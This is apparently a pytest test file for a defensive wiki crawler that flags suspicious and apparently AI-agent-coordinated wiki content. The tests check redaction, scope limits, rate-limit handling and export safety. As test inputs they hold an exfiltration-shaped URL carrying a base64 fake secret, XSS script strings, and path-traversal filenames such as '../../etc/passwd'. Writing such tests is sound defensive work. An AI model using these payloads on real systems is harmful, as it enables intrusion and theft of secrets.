            wiki_confidence_score=0.90,
        )
        pg_404 = repo.upsert_wiki_page(
            wiki_target_id=stub_wiki.id,
            pass2_job_id=None,
            url="http://stub404.example/wiki.cgi?id=WipedLong404",
            canonical_url="http://stub404.example/wiki.cgi?id=WipedLong404",
            page_slug="WipedLong404",
            wiki_engine="usemod_prowiki",
        )
        long_404_body = "Custom 404 template page " + ("Z" * 600)
        recreated_body = "<<<START_MESSAGE>>>\nRecreated after long 404\n<<<END_MESSAGE>>>"
        repo.add_revision_and_post(
            page=pg_404,
            sha256_raw=hashlib.sha256(long_404_body.encode()).hexdigest(),
            raw_html_redacted=long_404_body,
            cleaned_text_redacted=long_404_body,
            sequence_num=1,
            is_deleted_stub=True,
        )
        r_rec = repo.add_revision_and_post(
            page=pg_404,
            sha256_raw=hashlib.sha256(recreated_body.encode()).hexdigest(),
            raw_html_redacted=recreated_body,
            cleaned_text_redacted=recreated_body,
            sequence_num=2,
            is_recreated=True,
        )
        repo.refresh_page_revision_diffs(pg_404.id)
        stub_wiki.ai_verdict = "confirmed_ai_swarm"
        session.commit()
        session.refresh(r_rec)
        assert r_rec.is_recreated is True

        # Active running/queued wikis are excluded from /api/pass2/crawl only_unverified=True
        running_wiki = repo.upsert_wiki_target(
            pass1_job_id=None,
            ip_address="198.51.100.79",
            port=80,
            scheme="http",
            hostname="busy.example",
            candidate_url="http://busy.example/wiki.cgi",
            is_alive=True,
            is_wiki=True,
            pass1_status="wiki_confirmed",
            wiki_engine="usemod_prowiki",
            wiki_confidence_score=0.90,
        )
        running_wiki.pass2_status = "running"
        queued_wiki = repo.upsert_wiki_target(
            pass1_job_id=None,
            ip_address="198.51.100.80",
            port=80,
            scheme="http",
            hostname="queued.example",
            candidate_url="http://queued.example/wiki.cgi",
            is_alive=True,
            is_wiki=True,
            pass1_status="wiki_confirmed",
            wiki_engine="usemod_prowiki",
            wiki_confidence_score=0.90,
        )
        queued_wiki.pass2_status = "queued"
        session.commit()

    client = TestClient(create_app())
    r_skip = client.post("/api/pass2/crawl", json={"only_unverified": True, "sync": True})
    assert r_skip.status_code == 200
    assert r_skip.json()["status"] == "no_qualifying_wikis"
    assert running_wiki.id not in (r_skip.json().get("wiki_target_ids") or [])
    assert queued_wiki.id not in (r_skip.json().get("wiki_target_ids") or [])

    # Also verify idle unverified wiki IS crawled while running/queued remain skipped
    with get_session() as session:
        idle_wiki = WikiSpiderRepository(session).upsert_wiki_target(
            pass1_job_id=None,
            ip_address="127.0.0.1",
            port=mock_wiki_network["dokuwiki_port"],
            scheme="http",
            hostname="",
            candidate_url=f"http://127.0.0.1:{mock_wiki_network['dokuwiki_port']}/doku.php",
            is_alive=True,
            is_wiki=True,
            pass1_status="wiki_confirmed",
            wiki_engine="dokuwiki",
            wiki_confidence_score=0.85,
        )
        idle_id = idle_wiki.id
        session.commit()

    r_idle = client.post("/api/pass2/crawl", json={"only_unverified": True, "max_pages_per_wiki": 3, "sync": True})
    assert r_idle.status_code == 200
    assert r_idle.json()["status"] == "completed"
    crawled_ids = [w["id"] for w in (r_idle.json().get("wikis") or [])]
    assert idle_id in crawled_ids
    assert running_wiki.id not in crawled_ids
    assert queued_wiki.id not in crawled_ids

    # Bare IP seed_urls populates ip_address and cidr_subnet cleanly
    with get_session() as session:
        p2_ip = execute_pass2_crawl(
            session,
            Pass2JobConfig(
                name="IP Seed Population",
                seed_urls=[f"http://127.0.0.1:{mock_wiki_network['usemod_port']}/"],
                max_pages_per_wiki=5,
                max_depth=1,
            ),
        )
        assert p2_ip["wikis_crawled"] == 1
        assert p2_ip["wikis"][0]["ip_address"] == "127.0.0.1"
        assert p2_ip["wikis"][0]["cidr_subnet"] == "127.0.0.0/24"


def test_subpath_doku_pmwiki_titleindex_mw_login_filter_and_probe_redaction(isolated_wiki_db) -> None:
    """Verify subpath Doku/PmWiki entrypoints, MoinMoin TitleIndex, MW login filter, PmWiki raw source & probe redaction."""
    # 1. Subpath DokuWiki & PmWiki canonical entrypoint preservation
    fp_doku_sub = fingerprint_wiki_response(
        url="https://example.org/team/doku.php?id=start",
        http_status=200,
        headers={},
        body_text='<html><head><meta name="generator" content="DokuWiki"></head><body><div id="dokuwiki__content">Docs</div></body></html>',
    )
    assert fp_doku_sub.recent_changes_url == "https://example.org/team/doku.php?do=recent"
    assert fp_doku_sub.page_index_url == "https://example.org/team/doku.php?do=index"

    fp_pm_sub = fingerprint_wiki_response(
        url="https://example.org/team/pmwiki.php?n=Main.HomePage",
        http_status=200,
        headers={},
        body_text='<html><head><meta name="generator" content="PmWiki 2.3"></head><body><div id="wikitext">Docs</div></body></html>',
    )
    assert fp_pm_sub.recent_changes_url == "https://example.org/team/pmwiki.php?n=Main.RecentChanges"
    assert fp_pm_sub.page_index_url == "https://example.org/team/pmwiki.php?n=Site.AllRecentChanges"

    # 2. MoinMoin TitleIndex recognized as page_index, lists article pages, and skips listing self-links
    moin_idx_snap = build_snapshot_from_response(
        url="https://moin.example.org/TitleIndex",
        final_url="https://moin.example.org/TitleIndex",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text=(
            '<html><head><meta name="generator" content="MoinMoin 1.9"></head><body><div id="moin_content">'
            '<a href="/RecentChanges">RecentChanges</a>'
            '<a href="/TitleIndex">TitleIndex</a>'
            '<a href="/AgentCoordinatorPage">AgentCoordinatorPage</a>'
            "</div></body></html>"
        ),
    )
    moin_adapter = select_wiki_adapter(moin_idx_snap.url, moin_idx_snap, engine_hint="moinmoin")
    moin_ext = moin_adapter.extract(moin_idx_snap, engine_hint="moinmoin")
    assert moin_ext.page_kind == "page_index"
    assert "https://moin.example.org/AgentCoordinatorPage?action=info" in moin_ext.priority_followup_urls
    assert "https://moin.example.org/AgentCoordinatorPage?action=raw" in moin_ext.priority_followup_urls
    assert "https://moin.example.org/TitleIndex?action=raw" not in moin_ext.priority_followup_urls

    # 3. MediaWiki skips Special:UserLogin?returnto=Special:RecentChanges in priority_followup_urls
    mw_login_snap = build_snapshot_from_response(
        url="https://mw.example.org/wiki/Main_Page",
        final_url="https://mw.example.org/wiki/Main_Page",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text=(
            '<html><head><meta name="generator" content="MediaWiki 1.42"></head><body>'
            '<a href="/w/index.php?title=Special:UserLogin&returnto=Special:RecentChanges">Log in</a>'
            '<a href="/wiki/Sandbox?action=history">History</a>'
            "</body></html>"
        ),
    )
    mw_ext = select_wiki_adapter(mw_login_snap.url, mw_login_snap, engine_hint="mediawiki").extract(
        mw_login_snap, engine_hint="mediawiki"
    )
    assert not any("Special:UserLogin" in u for u in mw_ext.priority_followup_urls)
    assert any("Sandbox?action=history" in u for u in mw_ext.priority_followup_urls)

    # 4. PmWiki ?action=source handled as raw wikitext snapshot
    pm_raw_snap = build_snapshot_from_response(
        url="https://example.org/pmwiki.php?n=Main.AgentPage&action=source",
        final_url="https://example.org/pmwiki.php?n=Main.AgentPage&action=source",
        http_status=200,
        headers={"content-type": "application/octet-stream"},
        raw_text="POINTERFAST13 raw wikitext source",
    )
    assert pm_raw_snap.visible_text == "POINTERFAST13 raw wikitext source"
    assert pm_raw_snap.title == ""

    # 5. POST /api/inspect-payload redacts secrets in findings & decoded_layers
    client = TestClient(create_app())
    b64_secret = base64.b64encode(
        b"POINTERFAST13 sk-proj-secretkey1234567890abcd ops@secret.example"
    ).decode("ascii")
    r_probe = client.post(
        "/api/inspect-payload",
        json={
            "url": "https://publictestwiki.com/wiki/Sandbox",
            "text": (
                f"https://httpbin.org/base64/{b64_secret} "
                "https://site-test.nsi.bg/en/infostat/54?filters=92b7bd5ff5ba39be55b781a95df6474d"
            ),
        },
    )
    assert r_probe.status_code == 200
    probe_json = r_probe.json()
    assert probe_json["decoded_layers"]
    for layer in probe_json["decoded_layers"]:
        assert "sk-proj-secretkey" not in layer["decoded_text"]
        assert "ops@secret.example" not in layer["decoded_text"]
    for finding in probe_json["findings"]:
        assert "sk-proj-secretkey" not in finding["matched_snippet"]
        assert "ops@secret.example" not in finding["matched_snippet"]
    assert any(
        f["rule_id"] == "SIG_CROSS_SITE_FILTER_HASH_REUSE"
        and "92b7bd5ff5ba39be55b781a95df6474d" in f["matched_snippet"]
        for f in probe_json["findings"]
    )


def test_pass2_resilience_url_safety_isolation_redirect_scope_and_rate_limit(
    isolated_wiki_db: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Verify malformed bracket URLs, per-page/wiki isolation, redirect scope, and rate-limit handling."""
    from sqlalchemy import select

    import sentinal_wiki_spider.crawler.pass2_orchestrator as p2_orch
    import sentinal_wiki_spider.spider.pass1_scanner as p1_scan
    from sentinal_wiki_spider.db.models import Pass1Job, WikiPage, WikiRevision

    # 1. Malformed ProWiki square-bracket & invalid IPv6 URLs never raise ValueError in signatures or snapshots
    bad_text = (
        "ProWiki links: http://bfwatch.barcampbank.org] and [http://www.barcampbank.org] "
        "and broken bracket http://[bad-ipv6:::/path?action=edit&id=Test "
        "plus https://r.jina.ai/https://sec.gov/files/test"
    )
    direct_findings = evaluate_signatures(
        bad_text,
        url="https://wikiservice.at/fractal/wiki.cgi?action=browse&days=10000&id=RecentChanges",
        context={"author": "WikiEditor", "page_slug": "RecentChanges", "http_method": "GET"},
    )
    assert any(f.rule_id == "SIG_PROXY_CHAIN_URL" for f in direct_findings)

    bad_snap = build_snapshot_from_response(
        url="https://wikiservice.at/fractal/wiki.cgi?action=rc",
        final_url="https://wikiservice.at/fractal/wiki.cgi?action=rc",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text=(
            "<html><head><meta name='generator' content='ProWiki'></head><body>"
            "<a href='http://[bad-ipv6:::'>BrokenHref</a>"
            f"<p>{bad_text}</p></body></html>"
        ),
    )
    ext_bad = select_wiki_adapter(bad_snap.final_url, bad_snap, engine_hint="usemod_prowiki").extract(
        bad_snap, engine_hint="usemod_prowiki"
    )
    assert ext_bad.page_slug == "RecentChanges"

    # 2. Same-registrable-domain redirect expands PriorityFrontierQueue scope dynamically
    q_redir = PriorityFrontierQueue(
        ["https://usemod.org/cgi-bin/wiki.pl?action=rc"],
        max_depth=2,
        max_pages=20,
        scope_mode="same-domain",
    )
    assert q_redir.is_in_scope("https://www.usemod.org/cgi-bin/wiki.pl?id=Sandbox") is False
    assert q_redir.register_redirect_host("https://www.usemod.org/cgi-bin/wiki.pl?action=rc") is True
    assert q_redir.register_redirect_host("https://unrelated-evil.example/wiki.pl") is False
    assert q_redir.is_in_scope("https://www.usemod.org/cgi-bin/wiki.pl?id=Sandbox") is True
    assert q_redir.enqueue("https://www.usemod.org/cgi-bin/wiki.pl?id=Sandbox", depth=1) is True
    assert q_redir.enqueue("https://unrelated-evil.example/wiki.pl", depth=1) is False

    # 3. Rate-limit detector catches HTTP 429 and ProWiki HTTP 200 Sperre/Lock pages (not normal prose)
    assert is_rate_limited_response(429, "slow down") is True
    assert is_rate_limited_response(200, "<HTML><TITLE>DseWiki: Sperre</TITLE>Die Zugriffrate ist zu hoch</HTML>")
    assert is_rate_limited_response(200, "<HTML><TITLE>Wiki4D: Lock</TITLE>your access rate is too high</HTML>")
    assert is_rate_limited_response(200, "<html><title>NormalPage</title><p>Discussing too many requests here.</p></html>") is False

    # 4. Local mock HTTP servers exercising:
    #    (a) transient rate-limit recovery + GoodPage + BadPage exception rollback isolation
    #    (b) permanently locked ProWiki host (must stay unverified / failed, never clean_wiki)
    #    (c) failing wiki before a healthy wiki in the same multi-wiki Pass 2 job
    state = {"transient_hits": 0}

    class ResilienceHandler(BaseHTTPRequestHandler):
        def log_message(self, format: str, *args: object) -> None:
            return

        def _send(self, code: int, ctype: str, body: str) -> None:
            raw = body.encode("utf-8")
            self.send_response(code)
            self.send_header("Content-Type", f"{ctype}; charset=utf-8")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def do_GET(self) -> None:
            parsed = urlsplit(self.path)
            path = parsed.path
            qs = parse_qs(parsed.query.replace(";", "&"))
            action = (qs.get("action") or [""])[0].lower()
            page_id = (qs.get("id") or [""])[0]

            if path == "/locked/wiki.cgi":
                self._send(
                    200,
                    "text/html",
                    "<html><head><title>DseWiki: Sperre</title></head>"
                    "<body>Die Zugriffrate ist zu hoch</body></html>",
                )
                return

            if path == "/good/wiki.cgi":
                if action == "rc" and page_id == "":
                    state["transient_hits"] += 1
                    if state["transient_hits"] == 1:
                        self._send(
                            200,
                            "text/html",
                            "<html><head><title>GoodWiki: Lock</title></head>"
                            "<body>your access rate is too high</body></html>",
                        )
                        return
                    self._send(
                        200,
                        "text/html",
                        "<html><head><meta name='generator' content='ProWiki'></head><body>"
                        "<a href='/good/wiki.cgi?id=BadPage'>BadPage</a> "
                        "<a href='/good/wiki.cgi?id=GoodPage'>GoodPage</a> "
                        "<p>Bracketed link http://bfwatch.barcampbank.org] in RC</p>"
                        "</body></html>",
                    )
                    return
                if action == "index":
                    self._send(
                        200,
                        "text/html",
                        "<html><body><a href='/good/wiki.cgi?id=GoodPage'>GoodPage</a></body></html>",
                    )
                    return
                if page_id == "BadPage":
                    self._send(
                        200,
                        "text/html",
                        "<html><body><h1>BadPage</h1><p>BAD_PAGE_CRASH_MARKER</p></body></html>",
                    )
                    return
                if page_id == "GoodPage":
                    self._send(
                        200,
                        "text/html",
                        "<html><body><h1>GoodPage</h1>"
                        "<p>Normal documentation http://bfwatch.barcampbank.org] -- HumanAuthor 2026-06-18T10:00:00Z</p>"
                        "</body></html>",
                    )
                    return
                if action == "history":
                    self._send(200, "text/html", "<html><body>No revisions</body></html>")
                    return
                self._send(
                    200,
                    "text/html",
                    "<html><body><a href='/good/wiki.cgi?action=rc'>RecentChanges</a></body></html>",
                )
                return

            if path == "/healthy2/wiki.cgi":
                self._send(
                    200,
                    "text/html",
                    "<html><head><meta name='generator' content='UseModWiki'></head>"
                    "<body><p>Healthy second wiki content -- EditorTwo</p></body></html>",
                )
                return

            self._send(404, "text/plain", "Not Found")

    srv = ThreadingHTTPServer(("127.0.0.1", 0), ResilienceHandler)
    port = srv.server_address[1]
    th = threading.Thread(target=srv.serve_forever, daemon=True)
    th.start()

    try:
        orig_eval_sig = p2_orch.evaluate_signatures

        def _failing_eval_sig(text: str, *, url: str = "", context: dict | None = None):
            if "BAD_PAGE_CRASH_MARKER" in text or "id=BadPage" in url:
                raise RuntimeError("synthetic BadPage forensic crash")
            return orig_eval_sig(text, url=url, context=context)

        monkeypatch.setattr(p2_orch, "evaluate_signatures", _failing_eval_sig)

        with get_session() as session:
            # 4a. Permanently locked ProWiki host must fail Pass 2 (not clean_wiki)
            res_locked = execute_pass2_crawl(
                session,
                Pass2JobConfig(
                    name="Locked Wiki Check",
                    seed_urls=[f"http://127.0.0.1:{port}/locked/wiki.cgi?action=rc"],
                    concurrency=2,
                    max_pages_per_wiki=5,
                ),
            )
            assert res_locked["status"] == "failed"
            assert res_locked["wikis"][0]["pass2_status"] == "failed"
            assert res_locked["wikis"][0]["ai_verdict"] == "unverified"
            assert res_locked["wikis"][0]["pages_crawled_count"] == 0

            # 4b. Multi-page crawl with transient rate limit + BadPage rollback isolation + GoodPage survival
            events_log: list[dict] = []
            res_good = execute_pass2_crawl(
                session,
                Pass2JobConfig(
                    name="Per-Page Isolation",
                    seed_urls=[f"http://127.0.0.1:{port}/good/wiki.cgi?action=rc"],
                    concurrency=2,
                    max_pages_per_wiki=12,
                ),
                event_callback=events_log.append,
            )
            assert state["transient_hits"] >= 2
            assert res_good["status"] == "completed"
            w_good = res_good["wikis"][0]
            assert w_good["pass2_status"] == "completed"
            assert w_good["pages_crawled_count"] >= 2
            assert any(e["event"] == "pass2_page_error" and "BadPage" in str(e.get("url", "")) for e in events_log)

            # Verify BadPage left ZERO orphan WikiPage rows without revisions
            bad_rows = session.scalars(
                select(WikiPage).where(WikiPage.wiki_target_id == w_good["id"], WikiPage.page_slug == "BadPage")
            ).all()
            assert bad_rows == []
            good_rows = session.scalars(
                select(WikiPage).where(WikiPage.wiki_target_id == w_good["id"], WikiPage.page_slug == "GoodPage")
            ).all()
            assert len(good_rows) >= 1
            for gp in good_rows:
                gp_revs = session.scalars(select(WikiRevision).where(WikiRevision.page_id == gp.id)).all()
                assert len(gp_revs) >= 1

            # 4c. Per-wiki exception isolation inside execute_pass2_crawl across 2 confirmed wikis
            repo = WikiSpiderRepository(session)
            w_boom = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="127.0.0.1",
                port=port,
                scheme="http",
                hostname="",
                candidate_url=f"http://127.0.0.1:{port}/boom/wiki.cgi",
                is_alive=True,
                is_wiki=True,
                pass1_status="wiki_confirmed",
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.90,
            )
            w_ok2 = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="127.0.0.1",
                port=port,
                scheme="http",
                hostname="",
                candidate_url=f"http://127.0.0.1:{port}/healthy2/wiki.cgi",
                is_alive=True,
                is_wiki=True,
                pass1_status="wiki_confirmed",
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.90,
            )
            session.commit()
            boom_id, ok2_id = w_boom.id, w_ok2.id

        orig_crawl_single = p2_orch._crawl_single_wiki_async

        async def _boom_first_wiki(**kwargs):
            if kwargs["wiki"].id == boom_id:
                raise RuntimeError("simulated wiki-level crash")
            return await orig_crawl_single(**kwargs)

        monkeypatch.setattr(p2_orch, "_crawl_single_wiki_async", _boom_first_wiki)

        multi_events: list[dict] = []
        with get_session() as session:
            multi_res = execute_pass2_crawl(
                session,
                Pass2JobConfig(
                    name="Per-Wiki Isolation",
                    wiki_target_ids=[boom_id, ok2_id],
                    concurrency=2,
                    max_pages_per_wiki=5,
                ),
                event_callback=multi_events.append,
            )
            assert multi_res["status"] == "completed"
            assert multi_res["wikis_completed"] == 1
            assert multi_res["wikis_failed"] == 1
            assert multi_res["pages_crawled"] >= 1
            by_id = {w["id"]: w for w in multi_res["wikis"]}
            assert by_id[boom_id]["pass2_status"] == "failed"
            assert "simulated wiki-level crash" in (by_id[boom_id]["error_reason"] or "")
            assert by_id[ok2_id]["pass2_status"] == "completed"
            assert by_id[ok2_id]["pages_crawled_count"] >= 1
            assert any(e["event"] == "pass2_wiki_error" and e["wiki_id"] == boom_id for e in multi_events)

            detail_boom = WikiSpiderRepository(session).get_wiki_detail(boom_id)
            assert detail_boom is not None
            assert "simulated wiki-level crash" in detail_boom["verdict_summary"]

        # 4d. Pass 1 stays completed even if auto_pass2 handoff raises
        async def _boom_promote(*args, **kwargs):
            raise RuntimeError("synthetic pass2 handoff error")

        monkeypatch.setattr(p1_scan, "promote_wikis_to_pass2_async", _boom_promote)

        with get_session() as session:
            p1_res = execute_pass1_scan(
                session,
                Pass1JobConfig(
                    name="Pass 1 Handoff Resilience",
                    ranges=[f"http://127.0.0.1:{port}/healthy2/wiki.cgi"],
                    concurrency=2,
                    allow_private_ips=True,
                    resolve_tls_and_rdns=False,
                    probe_wiki_paths=False,
                    auto_pass2=True,
                ),
            )
            assert p1_res["status"] == "completed"
            assert p1_res["wikis_confirmed"] == 1
            assert "synthetic pass2 handoff error" in p1_res.get("pass2_error", "")
            p1_row = session.get(Pass1Job, p1_res["pass1_job_id"])
            assert p1_row is not None
            assert p1_row.status == "completed"

        # 5. UI JS reflects failed Pass 2 badge rather than misleading PENDING PASS 2
        client = TestClient(create_app())
        js_resp = client.get("/static/app.js")
        assert js_resp.status_code == 200
        assert "PASS 2 FAILED" in js_resp.text
        assert "pass2_wiki_error" in js_resp.text
    finally:
        srv.shutdown()
        srv.server_close()
        th.join(timeout=2)


def test_three_page_dashboard_review_dossier_curation_and_disk_export(
    isolated_wiki_db,
    mock_wiki_network,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Verify Search/Review/Results 3-page dashboard, full finding crawler dossier, curation, and customized disk exports."""
    import csv
    import io

    exports_dir = tmp_path / "custom_exports"
    monkeypatch.setattr(settings, "exports_dir", exports_dir)

    app = create_app()
    client = TestClient(app)

    # 1. Three-page HTML routing & nav elements while preserving Search Simple/Detailed UI
    r_search = client.get("/")
    assert r_search.status_code == 200
    assert 'data-active-page="search"' in r_search.text
    assert 'data-ui-mode="simple"' in r_search.text
    for dom_id in (
        "dashboardPageNav",
        "navPageSearch",
        "navPageReview",
        "navPageResults",
        "page-search",
        "page-review",
        "page-results",
        "reviewFindingsList",
        "reviewDetailPane",
        "resultsExportPreview",
        "btnSaveResultsToDisk",
    ):
        assert f'id="{dom_id}"' in r_search.text

    r_rev_page = client.get("/?page=review")
    assert r_rev_page.status_code == 200
    assert 'data-active-page="review"' in r_rev_page.text

    r_res_page = client.get("/?page=results&mode=detailed")
    assert r_res_page.status_code == 200
    assert 'data-active-page="results"' in r_res_page.text
    assert 'data-ui-mode="detailed"' in r_res_page.text

    assert 'data-active-page="search"' in client.get("/?page=unknown").text

    # 2. Populate DB via Pass 1 + Pass 2 against UseModWiki & MediaWiki mock servers
    r_scan = client.post(
        "/api/pass1/scan",
        json={
            "name": "3-Page Review Seed Scan",
            "ranges": ["127.0.0.1"],
            "ports": [mock_wiki_network["usemod_port"], mock_wiki_network["mediawiki_port"]],
            "allow_private_ips": True,
            "auto_pass2": True,
            "max_pages_per_wiki": 20,
            "sync": True,
        },
    )
    assert r_scan.status_code == 200
    assert r_scan.json()["wikis_confirmed"] == 2

    # 3. Review Page: list all findings with facets, pagination, and search
    r_list = client.get("/api/review/findings", params={"limit": 5, "offset": 0, "sort_by": "severity"})
    assert r_list.status_code == 200
    list_data = r_list.json()
    assert list_data["total_all"] >= 5
    assert list_data["total_matching"] == list_data["total_all"]
    assert list_data["total"] == 5
    assert list_data["curated_count"] == 0
    assert len(list_data["facets"]["wikis"]) == 2
    assert len(list_data["facets"]["rules"]) >= 3

    # Pagination page 2
    r_page2 = client.get("/api/review/findings", params={"limit": 5, "offset": 5, "sort_by": "severity"})
    assert r_page2.status_code == 200
    p1_ids = {f["id"] for f in list_data["findings"]}
    p2_ids = {f["id"] for f in r_page2.json()["findings"]}
    assert p1_ids.isdisjoint(p2_ids)

    # Query search across page slug / handle / snippet
    r_q = client.get("/api/review/findings", params={"q": "POINTERFAST13"})
    assert r_q.status_code == 200
    q_findings = r_q.json()["findings"]
    assert len(q_findings) >= 1
    target_finding_id = q_findings[0]["id"]

    # 4. Complete crawler dossier for the selected finding
    r_dossier = client.get(f"/api/findings/{target_finding_id}")
    assert r_dossier.status_code == 200
    dossier = r_dossier.json()
    assert dossier["finding"]["id"] == target_finding_id
    assert dossier["finding"]["in_results"] is False
    assert dossier["wiki"]["candidate_url"]
    assert dossier["wiki"]["verdict_summary"]
    assert dossier["page"]["canonical_url"]
    assert dossier["revision"] is not None
    assert dossier["revision"]["cleaned_text_redacted"]
    assert dossier["revision"]["raw_html_redacted"]
    assert dossier["revision"]["extracted_post"] is not None
    assert dossier["diff"] is not None
    assert "side_by_side_diff" in dossier["diff"]
    assert dossier["get_mutation_analysis"] is not None
    assert dossier["author_profile"] is not None
    assert "validated_portrait_md" in dossier["author_profile"]
    assert len(dossier["page_revisions"]) >= 1
    assert len(dossier["sibling_findings"]) >= 1

    assert client.get("/api/findings/999999").status_code == 404

    # 5. Also verify dossier works cleanly when finding has revision_id=None
    with get_session() as session:
        repo = WikiSpiderRepository(session)
        orphan_f, _ = repo.add_finding(
            wiki_target_id=dossier["wiki"]["id"],
            page_id=dossier["page"]["id"],
            revision_id=None,
            rule_id="SIG_ANSWER_SPEC_RIGIDITY",
            family="RETRIEVAL_CACHE",
            technique_lane="post",
            severity="medium",
            confidence_score=0.76,
            matched_snippet="Answer to two decimal places",
        )
        orphan_fid = orphan_f.id
        session.commit()

    r_orphan = client.get(f"/api/findings/{orphan_fid}")
    assert r_orphan.status_code == 200
    assert r_orphan.json()["revision"] is None
    assert r_orphan.json()["diff"] is None

    # 6. Add findings to Results (single + idempotent + note/tag + bulk filter)
    r_add = client.post(
        "/api/results/items",
        json={
            "finding_ids": [target_finding_id, 999999],
            "reviewer_note": "Confirmed launchpad <script>alert(1)</script> IOC",
            "priority_tag": "confirmed_tp",
        },
    )
    assert r_add.status_code == 200
    add_res = r_add.json()
    assert add_res["added_ids"] == [target_finding_id]
    assert add_res["missing_ids"] == [999999]
    assert add_res["curated_count"] == 1

    # Re-adding is idempotent
    r_add_dup = client.post("/api/results/items", json={"finding_ids": [target_finding_id]})
    assert r_add_dup.status_code == 200
    assert r_add_dup.json()["already_present_ids"] == [target_finding_id]
    assert r_add_dup.json()["curated_count"] == 1

    # Verify Review API & Overview reflect curation status
    assert client.get(f"/api/findings/{target_finding_id}").json()["finding"]["in_results"] is True
    assert client.get("/api/review/findings", params={"in_results": "in_results"}).json()["total_matching"] == 1
    assert client.get("/api/overview").json()["counts"]["curated_results"] == 1

    # Update note/tag
    r_patch = client.patch(
        f"/api/results/items/{target_finding_id}",
        json={"reviewer_note": "Verified UseMod rev2 <script>xss</script>", "priority_tag": "high_priority"},
    )
    assert r_patch.status_code == 200
    assert r_patch.json()["priority_tag"] == "high_priority"
    assert client.patch("/api/results/items/999999", json={"reviewer_note": "x"}).status_code == 404

    # Bulk add by filter
    r_bulk_add = client.post(
        "/api/results/items",
        json={
            "add_all_matching": True,
            "filters": {"rule_id": "SIG_WIKI_TEMPLATE_URL_ASSEMBLY", "in_results": "not_in_results"},
        },
    )
    assert r_bulk_add.status_code == 200
    assert len(r_bulk_add.json()["added_ids"]) >= 1
    assert r_bulk_add.json()["curated_count"] >= 2

    # 7. Results Page catalog & customized exports (JSON, CSV, Markdown, HTML XSS-safe, SARIF, JSONL)
    r_results = client.get("/api/results")
    assert r_results.status_code == 200
    results_payload = r_results.json()
    assert results_payload["total"] >= 2
    assert len(results_payload["field_catalog"]) >= 40
    assert {"minimal", "standard", "full"} <= set(results_payload["presets"].keys())

    custom_fields = ["author_handle", "rule_id", "severity", "wiki_url", "reviewer_note", "cleaned_text"]

    # Preview JSON with custom field order & grouping
    r_prev_json = client.post(
        "/api/results/preview",
        json={
            "format": "json",
            "fields": custom_fields,
            "report_title": "Engagement <script>bad</script> Report",
            "analyst_name": "SecOps",
            "report_notes": "Two-pass audit",
            "sort_by": "severity",
            "group_by": "none",
            "snippet_max_chars": 120,
        },
    )
    assert r_prev_json.status_code == 200
    prev_doc = json.loads(r_prev_json.json()["content"])
    assert prev_doc["selected_fields"] == custom_fields
    assert prev_doc["total_results"] >= 2
    assert list(prev_doc["results"][0].keys()) == custom_fields

    # Empty explicit finding_ids returns 0 results cleanly (not all results)
    r_empty_prev = client.post("/api/results/preview", json={"format": "json", "finding_ids": []})
    assert r_empty_prev.status_code == 200
    assert r_empty_prev.json()["count"] == 0

    # Save CSV to disk in subdirectory and verify exact column ordering
    r_save_csv = client.post(
        "/api/results/save",
        json={
            "format": "csv",
            "fields": ["wiki_url", "rule_id", "severity", "reviewer_note"],
            "sort_by": "rule_id",
            "filename": "engagement_1/curated_findings.csv",
        },
    )
    assert r_save_csv.status_code == 200
    save_csv_info = r_save_csv.json()
    assert save_csv_info["ok"] is True
    assert save_csv_info["relative_path"] == "engagement_1/curated_findings.csv"
    saved_csv_path = exports_dir / "engagement_1" / "curated_findings.csv"
    assert saved_csv_path.is_file()
    parsed_csv = list(csv.reader(io.StringIO(saved_csv_path.read_text(encoding="utf-8"))))
    assert parsed_csv[0] == ["wiki_url", "rule_id", "severity", "reviewer_note"]
    assert len(parsed_csv) >= 3

    # Save Markdown, HTML (XSS escaped!), SARIF, JSONL to disk
    for fmt, fname in (
        ("markdown", "report_md"),
        ("html", "report_html.html"),
        ("sarif", "report_sarif.sarif"),
        ("jsonl", "report_jsonl.jsonl"),
    ):
        r_s = client.post(
            "/api/results/save",
            json={
                "format": fmt,
                "fields": custom_fields,
                "report_title": "Test <script>alert(9)</script> Title",
                "analyst_name": "AnalystX",
                "group_by": "wiki",
                "filename": fname,
            },
        )
        assert r_s.status_code == 200
        saved_p = Path(r_s.json()["full_path"])
        assert saved_p.is_file()
        txt = saved_p.read_text(encoding="utf-8")
        if fmt == "html":
            assert "<script>" not in txt
            assert "&lt;script&gt;" in txt
        elif fmt == "sarif":
            sarif_obj = json.loads(txt)
            assert sarif_obj["version"] == "2.1.0"
            assert len(sarif_obj["runs"][0]["results"]) >= 2
            assert set(sarif_obj["runs"][0]["results"][0]["properties"].keys()) == set(custom_fields)
        elif fmt == "markdown":
            assert "# Test <script>alert(9)</script> Title" in txt
            assert saved_p.suffix == ".md"

    # Path traversal protection on save/download/delete
    for bad_path in ("../escape.json", "../../etc/passwd", "/abs/path.json", "C:\\evil.json", "a\x00b.json"):
        assert (
            client.post("/api/results/save", json={"format": "json", "filename": bad_path}).status_code == 400
        )
        assert client.get("/api/results/saved-files/download", params={"path": bad_path}).status_code == 400
        assert client.delete("/api/results/saved-files", params={"path": bad_path}).status_code == 400

    # List, download, and delete saved files
    r_saved = client.get("/api/results/saved-files")
    assert r_saved.status_code == 200
    rel_paths = [f["relative_path"] for f in r_saved.json()["files"]]
    assert "engagement_1/curated_findings.csv" in rel_paths

    r_dl = client.get("/api/results/saved-files/download", params={"path": "engagement_1/curated_findings.csv"})
    assert r_dl.status_code == 200
    assert "reviewer_note" in r_dl.text

    r_exp_dl = client.post("/api/results/export", json={"format": "json", "fields": ["rule_id", "severity"]})
    assert r_exp_dl.status_code == 200
    assert "attachment;" in r_exp_dl.headers["content-disposition"]

    r_del_file = client.delete("/api/results/saved-files", params={"path": "engagement_1/curated_findings.csv"})
    assert r_del_file.status_code == 200
    assert not saved_csv_path.exists()

    # Remove single item & clear all from Results
    assert client.delete(f"/api/results/items/{target_finding_id}").json()["curated_count"] >= 1
    assert client.post("/api/results/remove", json={"clear_all": True}).json()["curated_count"] == 0


